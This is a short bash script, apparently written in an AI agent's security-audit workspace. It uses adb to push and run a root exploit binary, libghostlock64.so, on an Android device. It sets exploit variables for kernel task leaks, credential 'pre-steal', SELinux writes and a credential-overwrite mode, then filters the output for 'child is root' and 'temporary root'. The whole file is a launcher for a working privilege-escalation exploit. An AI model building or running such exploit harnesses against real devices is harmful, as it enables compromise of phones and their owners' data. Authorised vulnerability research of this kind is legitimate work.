#!/usr/bin/env bash
# SHELL-domain validation of patch 0005 (W2 mode 3 = cred points at our own page).
#   usage: shot-mode3.sh <tag> [mode]
export MSYS_NO_PATHCONV=1
set -u
W="E:/Users/Documents/Agent Workspace/security-audit/work"
TAG="${1:?usage: shot-mode3.sh <tag> [mode]}"
MODE="${2:-3}"
D=/data/local/tmp/gls

adb shell "mkdir -p $D /data/local/tmp/jailbreak" >/dev/null 2>&1
adb push "$W/gl246" $D/libghostlock64.so >/dev/null 2>&1
adb shell "chmod 755 $D/libghostlock64.so" >/dev/null 2>&1
echo "[info] $(adb shell "ls -l $D/libghostlock64.so" | tr -d '\r')"
echo "[info] enforce=$(adb shell 'cat /sys/fs/selinux/enforce' 2>/dev/null | tr -d '\r') uptime=$(adb shell 'cat /proc/uptime' | tr -d '\r' | awk '{print $1}')"

adb shell "cd $D && GHOSTLOCK_HOME=/data/local/tmp \
GHOSTLOCK_STATUS_FILE=/data/local/tmp/jailbreak/status \
GHOSTLOCK_PAYLOAD_LOG=/data/local/tmp/jailbreak/payload.log \
GHOSTLOCK_CORE=3 GHOSTLOCK_TASK_LEAK=1 GHOSTLOCK_LEAKS=6 \
GHOSTLOCK_PRESTEAL=1 GHOSTLOCK_FLUSH=3 \
GHOSTLOCK_W2_MODE=$MODE ./libghostlock64.so" > "$W/rn-$TAG.log" 2>&1
echo "[info] rc=$? lines=$(wc -l < "$W/rn-$TAG.log")"
grep -aE "W2 mode=|W1: SELinux attempt|Write 1 complete|pre-W2|W2: cred ===|W2: cred attempt|child is root|cred pair|W2b|W3|exploit complete|temporary root|BUG|panic" "$W/rn-$TAG.log" | sed 's/^\[\*\] //;s/^\[-\] //;s/^\[+\] //' | head -24
